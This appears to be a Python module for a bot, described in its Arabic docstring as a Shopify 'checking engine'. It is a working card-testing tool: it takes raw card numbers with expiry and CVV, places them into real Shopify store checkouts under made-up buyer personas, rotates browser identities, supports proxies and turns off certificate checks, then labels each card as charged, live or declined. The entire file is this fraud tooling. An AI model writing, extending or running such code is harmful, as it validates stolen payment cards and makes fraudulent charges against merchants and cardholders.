"""محرك فحص Shopify — وحدة مكتبية غير تفاعلية تعمل داخل البوت."""
import asyncio
import os
import random
import re
import time
from urllib.parse import urlparse

import httpx

CREDIT = os.getenv("CREDIT_TEXT", "Shopify Engine v3")
TIMEOUT = float(os.getenv("SHOPIFY_TIMEOUT", "45"))
POLLS = int(os.getenv("SHOPIFY_POLLS", "8"))
POLL_DELAY = float(os.getenv("SHOPIFY_POLL_DELAY", "3"))

STATUSES = ("CHARGED", "APPROVED", "LIVE", "3DS", "DECLINED", "ERROR")
SUCCESS = ("CHARGED", "APPROVED", "LIVE", "3DS")

UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
]

HTML_ACCEPT = ("text/html,application/xhtml+xml,application/xml;q=0.9,"
               "image/avif,image/webp,image/apng,*/*;q=0.8")

SESSION_ENDPOINTS = (
    "https://deposit.us.shopifycs.com/sessions",
    "https://checkout.pci.shopifyinc.com/sessions",
    "https://checkout.shopifycs.com/sessions",
)

PERSONAS = (
    ("John", "Smith", "123 Main St", "Portland", "ME", "04101", "2075550199"),
    ("Emily", "Johnson", "456 Oak Ave", "Portland", "ME", "04102", "2075550144"),
    ("Alex", "Williams", "789 Pine Rd", "Portland", "ME", "04103", "2075550177"),
    ("Sarah", "Brown", "321 Elm St", "Bangor", "ME", "04401", "2075550123"),
    ("Michael", "Garcia", "654 Maple Dr", "Lewiston", "ME", "04240", "2075550155"),
)

GRAPHQL_SUBMIT = (
    'mutation SubmitForCompletion($input:NegotiationInput!,$attemptToken:String!,'
    '$metafields:[MetafieldInput!],$postPurchaseInquiryResult:PostPurchaseInquiryResultCode,'
    '$analytics:AnalyticsInput){submitForCompletion(input:$input attemptToken:$attemptToken '
    'metafields:$metafields postPurchaseInquiryResult:$postPurchaseInquiryResult '
    'analytics:$analytics){...on SubmitSuccess{receipt{...ReceiptDetails __typename}__typename}'
    '...on SubmitAlreadyAccepted{receipt{...ReceiptDetails __typename}__typename}'
    '...on SubmitFailed{reason __typename}...on SubmitRejected{errors{...on NegotiationError'
    '{code localizedMessage __typename}__typename}__typename}...on Throttled{pollAfter pollUrl '
    'queueToken __typename}...on CheckpointDenied{redirectUrl __typename}'
    '...on SubmittedForCompletion{receipt{...ReceiptDetails __typename}__typename}__typename}}'
    'fragment ReceiptDetails on Receipt{...on ProcessedReceipt{id token __typename}'
    '...on ProcessingReceipt{id pollDelay __typename}...on ActionRequiredReceipt{id __typename}'
    '...on FailedReceipt{id processingError{...on PaymentFailed{code messageUntranslated '
    '__typename}__typename}__typename}__typename}'
)

GRAPHQL_POLL = (
    'query PollForReceipt($receiptId:ID!,$sessionToken:String!){receipt(receiptId:$receiptId,'
    'sessionInput:{sessionToken:$sessionToken}){...ReceiptDetails __typename}}'
    'fragment ReceiptDetails on Receipt{...on ProcessedReceipt{id token redirectUrl '
    'orderIdentity{buyerIdentifier id __typename}__typename}...on ProcessingReceipt{id pollDelay '
    '__typename}...on ActionRequiredReceipt{id action{...on CompletePaymentChallenge{offsiteRedirect '
    'url __typename}__typename}__typename}...on FailedReceipt{id processingError{...on PaymentFailed'
    '{code messageUntranslated hasOffsitePaymentMethod __typename}__typename}__typename}__typename}'
)


def _ua():
    return random.choice(UAS)


def find_between(s, start, end):
    try:
        if start in s and end in s:
            return s.split(start)[1].split(end)[0]
    except Exception:
        pass
    return ""


def parse_card(raw):
    """cc|mm|yy|cvv -> tuple أو None."""
    if not raw:
        return None
    s = (str(raw).strip()
         .replace(" ", "").replace("/", "|").replace(":", "|")
         .replace(",", "|").replace(";", "|"))
    parts = [p for p in s.split("|") if p]
    if len(parts) < 4:
        return None
    cc, mm, yy, cvv = parts[0], parts[1], parts[2], parts[3]
    if not cc.isdigit() or not 12 <= len(cc) <= 19:
        return None
    if not mm.isdigit() or not 1 <= int(mm) <= 12:
        return None
    mm = mm.zfill(2)
    if not yy.isdigit():
        return None
    yy = yy[-2:]
    if not cvv.isdigit() or not 3 <= len(cvv) <= 4:
        return None
    return cc, mm, yy, cvv


def mask(card):
    s = str(card).replace(" ", "")
    num = re.split(r"[|/,;:]", s)[0]
    if len(num) < 10:
        return s
    return f"{num[:6]}{'x' * (len(num) - 10)}{num[-4:]}"


def clean_site(site):
    s = str(site).strip().rstrip("/")
    if not s.startswith(("http://", "https://")):
        s = "https://" + s
    return s


def persona():
    f, l, a1, city, st, zp, ph = random.choice(PERSONAS)
    email = f"{f.lower()}.{l.lower()}{random.randint(1, 9999)}@gmail.com"
    return {"fname": f, "lname": l, "email": email, "phone": ph,
            "add1": a1, "city": city, "state_short": st, "zip": zp}


class ShopifyChecker:
    """فحص Shopify Payments على متجر محدد."""

    def __init__(self, timeout=None):
        self.timeout = timeout or TIMEOUT

    # ---------- helpers ----------
    @staticmethod
    def _res(status, message="", **extra):
        d = {"status": status, "message": message or "-", "order": None,
             "price": None, "card": "", "site": "", "proxy": "direct", "elapsed": 0}
        d.update(extra)
        return d

    @staticmethod
    def _log(log, msg):
        if callable(log):
            try:
                log(f"[shopify] {msg}")
            except Exception:
                pass

    @staticmethod
    def _decline_text(r):
        try:
            d = r.json()
        except Exception:
            return f"HTTP {r.status_code}"
        errs = d.get("errors")
        if isinstance(errs, dict):
            out = []
            for v in errs.values():
                if isinstance(v, list):
                    out += [str(x) for x in v]
                else:
                    out.append(str(v))
            if out:
                return " | ".join(out)[:160]
        if isinstance(errs, list):
            return " | ".join(str(x) for x in errs)[:160]
        return str(d.get("message") or f"HTTP {r.status_code}")[:160]

    def _client(self, proxy):
        kw = dict(follow_redirects=True, timeout=self.timeout, verify=False)
        hd = {"user-agent": _ua(), "accept-language": "en-US,en;q=0.9"}
        if proxy:
            try:
                return httpx.AsyncClient(proxy=proxy, headers=hd, **kw)
            except TypeError:
                return httpx.AsyncClient(proxies=proxy, headers=hd, **kw)
        return httpx.AsyncClient(headers=hd, **kw)

    # ---------- public ----------
    async def check(self, site, cc, mm, yy, cvv, mode="charge", proxy=None, log=None):
        t0 = time.time()
        site = clean_site(site)
        card = f"{cc}|{mm}|{yy}|{cvv}"
        try:
            async with self._client(proxy) as s:
                res = await self._flow(s, site, cc, mm, yy, cvv, mode, log)
        except httpx.TimeoutException:
            res = self._res("ERROR", "Timeout")
        except httpx.HTTPError as e:
            res = self._res("ERROR", f"HTTP {type(e).__name__}")
        except Exception as e:
            res = self._res("ERROR", type(e).__name__)
        res.update(card=card, site=site, proxy=proxy or "direct",
                   elapsed=round(time.time() - t0, 2))
        return res

    # ---------- flow ----------
    async def _flow(self, s, site, cc, mm, yy, cvv, mode, log):
        L = lambda m: self._log(log, m)
        h = {"accept": HTML_ACCEPT, "user-agent": _ua()}
        host = urlparse(site).netloc

        try:
            pr = await s.get(f"{site}/products.json?limit=1", headers=h)
            product = (pr.json() or {}).get("products", [])[0]
            variant = product["variants"][0]
        except Exception:
            return self._res("ERROR", "No products")

        vid = variant["id"]
        handle = product["handle"]
        price = str(variant.get("price") or "")

        currency = ""
        try:
            cj0 = await s.get(f"{site}/cart.js", headers=h)
            currency = (cj0.json() or {}).get("currency") or ""
        except Exception:
            pass
        price_txt = f"{price} {currency}".strip() if price else None

        L(f"product={handle} variant={vid} price={price_txt}")

        try:
            await s.get(f"{site}/products/{handle}", headers=h)
            await s.get(f"{site}/cart.js", headers=h)
            ar = await s.post(
                f"{site}/cart/add.js",
                headers={**h, "content-type": "application/x-www-form-urlencoded",
                         "x-requested-with": "XMLHttpRequest"},
                data={"id": str(vid), "quantity": "1", "form_type": "product"})
        except Exception as e:
            return self._res("ERROR", f"Cart {type(e).__name__}", price=price_txt)

        if ar.status_code != 200:
            return self._res("ERROR", f"Cart add {ar.status_code}", price=price_txt)

        try:
            cart = (await s.get(f"{site}/cart.js", headers=h)).json()
        except Exception:
            return self._res("ERROR", "Cart read", price=price_txt)

        token = cart.get("token")
        if not token:
            return self._res("ERROR", "No cart token", price=price_txt)

        co_h = {**h, "content-type": "application/x-www-form-urlencoded",
                "origin": site, "referer": f"{site}/cart"}
        try:
            await s.get(f"{site}/checkout", headers=co_h)
            body = (await s.post(f"{site}/cart", headers=co_h,
                                 data={"checkout": "", "updates[]": "1"})).text
        except Exception as e:
            return self._res("ERROR", f"Checkout {type(e).__name__}", price=price_txt)

        m = re.search(r'name="serialized-sessionToken"\s+content="&quot;([^"]+)&quot;"', body)
        session_token = m.group(1) if m else None
        if not session_token:
            return self._res("ERROR", "No session token", price=price_txt)

        queue_token = find_between(body, "queueToken&quot;:&quot;", "&quot;")
        stable_id = find_between(body, "stableId&quot;:&quot;", "&quot;")
        pmi = find_between(body, "paymentMethodIdentifier&quot;:&quot;", "&quot;")
        if not stable_id:
            return self._res("ERROR", "No stable id", price=price_txt)

        p = persona()

        sessionid, last = None, ""
        for ep in SESSION_ENDPOINTS:
            try:
                jr = await s.post(ep, headers={
                    "authority": urlparse(ep).netloc,
                    "accept": "application/json",
                    "content-type": "application/json",
                    "origin": "https://checkout.shopifycs.com",
                    "referer": "https://checkout.shopifycs.com/",
                    "user-agent": _ua(),
                }, json={"credit_card": {
                    "number": cc, "month": mm, "year": yy,
                    "verification_value": cvv, "name": f"{p['fname']} {p['lname']}",
                }, "payment_session_scope": host})
                if jr.status_code == 200:
                    sessionid = (jr.json() or {}).get("id")
                    if sessionid:
                        L(f"session ok via {ep}")
                        break
                else:
                    last = self._decline_text(jr)
                    L(f"session {ep} -> {jr.status_code} {last}")
            except Exception as e:
                last = type(e).__name__

        if not sessionid:
            return self._res("DECLINED", last or "Session failed", price=price_txt)
        if mode == "check":
            return self._res("APPROVED", "Card live (session created)", price=price_txt)

        await asyncio.sleep(1)
        gql = f"{site}/checkouts/unstable/graphql"
        gh = {"authority": host, "accept": "application/json",
              "content-type": "application/json", "origin": site,
              "referer": f"{site}/", "user-agent": _ua(),
              "x-checkout-one-session-token": session_token,
              "x-checkout-web-deploy-stage": "production",
              "x-checkout-web-server-handling": "fast",
              "x-checkout-web-source-id": token}

        address = {"address1": p["add1"], "address2": "", "city": p["city"],
                   "countryCode": "US", "postalCode": p["zip"], "company": "",
                   "firstName": p["fname"], "lastName": p["lname"],
                   "zoneCode": p["state_short"], "phone": p["phone"]}

        receipt_id, soft = None, ("TAX_NEW_TAX_MUST_BE_ACCEPTED", "WAITING_PENDING_TERMS")

        for attempt in range(2):
            payload = {
                "query": GRAPHQL_SUBMIT,
                "variables": {
                    "input": {
                        "checkpointData": None,
                        "sessionInput": {"sessionToken": session_token},
                        "queueToken": queue_token,
                        "discounts": {"lines": [], "acceptUnexpectedDiscounts": True},
                        "delivery": {
                            "deliveryLines": [{
                                "selectedDeliveryStrategy": {
                                    "deliveryStrategyMatchingConditions": {
                                        "estimatedTimeInTransit": {"any": True},
                                        "shipments": {"any": True}},
                                    "options": {}},
                                "targetMerchandiseLines": {"lines": [{"stableId": stable_id}]},
                                "destination": {"streetAddress": address},
                                "deliveryMethodTypes": ["SHIPPING"],
                                "expectedTotalPrice": {"any": True},
                                "destinationChanged": True}],
                            "noDeliveryRequired": [], "useProgressiveRates": False,
                            "prefetchShippingRatesStrategy": None},
                        "merchandise": {"merchandiseLines": [{
                            "stableId": stable_id,
                            "merchandise": {"productVariantReference": {
                                "id": f"gid://shopify/ProductVariantMerchandise/{vid}",
                                "variantId": f"gid://shopify/ProductVariant/{vid}",
                                "properties": [], "sellingPlanId": None,
                                "sellingPlanDigest": None}},
                            "quantity": {"items": {"value": 1}},
                            "expectedTotalPrice": {"any": True},
                            "lineComponentsSource": None, "lineComponents": []}]},
                        "payment": {
                            "totalAmount": {"any": True},
                            "paymentLines": [{
                                "paymentMethod": {"directPaymentMethod": {
                                    "paymentMethodIdentifier": pmi,
                                    "sessionId": sessionid,
                                    "billingAddress": {"streetAddress": address},
                                    "cardSource": None}},
                                "amount": {"any": True}, "dueAt": None}],
                            "billingAddress": {"streetAddress": address}},
                        "buyerIdentity": {
                            "buyerIdentity": {"presentmentCurrency": currency or "USD",
                                              "countryCode": "US"},
                            "contactInfoV2": {"emailOrSms": {"value": p["email"],
                                                             "emailOrSmsChanged": False}},
                            "marketingConsent": [{"email": {"value": p["email"]}}],
                            "shopPayOptInPhone": {"countryCode": "US"}},
                        "tip": {"tipLines": []},
                        "taxes": {"proposedAllocations": None,
                                  "proposedTotalAmount": {"value": {
                                      "amount": "0", "currencyCode": currency or "USD"}},
                                  "proposedTotalIncludedAmount": None,
                                  "proposedMixedStateTotalAmount": None,
                                  "proposedExemptions": []},
                        "note": {"message": None, "customAttributes": []},
                        "localizationExtension": {"fields": []},
                        "nonNegotiableTerms": None,
                        "scriptFingerprint": {"signature": None, "signatureUuid": None,
                                              "lineItemScriptChanges": [],
                                              "paymentScriptChanges": [],
                                              "shippingScriptChanges": []},
                        "optionalDuties": {"buyerRefusesDuties": False},
                    },
                    "attemptToken": f"{token}-{random.random()}",
                    "metafields": [],
                    "analytics": {
                        "requestUrl": f"{site}/checkouts/cn/{token}",
                        "pageId": (f"{random.randint(0x10000000, 0xFFFFFFFF):08x}-"
                                   f"{random.randint(0x1000, 0xFFFF):04X}-"
                                   f"{random.randint(0x1000, 0xFFFF):04X}-"
                                   f"{random.randint(0x1000, 0xFFFF):04X}-"
                                   f"{random.randint(0x100000000000, 0xFFFFFFFFFFFF):012X}")},
                },
                "operationName": "SubmitForCompletion",
            }

            try:
                gr = await s.post(gql, headers=gh, json=payload)
            except Exception as e:
                return self._res("ERROR", f"GraphQL {type(e).__name__}", price=price_txt)

            if gr.status_code != 200:
                if attempt == 0:
                    await asyncio.sleep(2)
                    continue
                return self._res("ERROR", f"GraphQL {gr.status_code}", price=price_txt)

            try:
                comp = (gr.json().get("data") or {}).get("submitForCompletion") or {}
            except Exception:
                return self._res("ERROR", "GraphQL parse", price=price_txt)

            tn = comp.get("__typename") or ""
            L(f"submit -> {tn}")

            if comp.get("receipt"):
                receipt_id = comp["receipt"].get("id")
            if tn == "SubmitFailed":
                return self._res("DECLINED", str(comp.get("reason") or "Failed"),
                                 price=price_txt)
            if comp.get("errors"):
                codes = [e.get("code") for e in comp["errors"] if e.get("code")]
                msgs = [e.get("localizedMessage") for e in comp["errors"] if e.get("localizedMessage")]
                hard = [c for c in codes if c not in soft]
                if hard:
                    return self._res("DECLINED", " | ".join(hard)[:160], price=price_txt)
                if msgs:
                    last = " | ".join(msgs)[:160]
                if attempt == 0:
                    await asyncio.sleep(2)
                    continue
                return self._res("DECLINED", last or "Soft errors", price=price_txt)
            if receipt_id:
                break

        if not receipt_id:
            return self._res("ERROR", "No receipt", price=price_txt)

        poll = {"query": GRAPHQL_POLL,
                "variables": {"receiptId": receipt_id, "sessionToken": session_token},
                "operationName": "PollForReceipt"}

        for _ in range(POLLS):
            await asyncio.sleep(POLL_DELAY)
            try:
                prr = await s.post(gql, headers=gh, json=poll)
                rec = (prr.json().get("data") or {}).get("receipt") or {}
            except Exception:
                continue
            tn = rec.get("__typename") or ""
            if tn == "ProcessedReceipt" or rec.get("orderIdentity"):
                oid = (rec.get("orderIdentity") or {}).get("id", "N/A")
                return self._res("CHARGED", f"Order {oid}", order=oid, price=price_txt)
            if tn == "ActionRequiredReceipt":
                return self._res("3DS", "3D Secure required", price=price_txt)
            if tn == "FailedReceipt":
                err = (rec.get("processingError") or {})
                return self._res("DECLINED",
                                 str(err.get("code") or "Declined"), price=price_txt)
            if tn == "ProcessingReceipt":
                delay = rec.get("pollDelay")
                if isinstance(delay, (int, float)) and delay > 0:
                    await asyncio.sleep(min(delay, 5))

        return self._res("ERROR", "Poll timeout", price=price_txt)
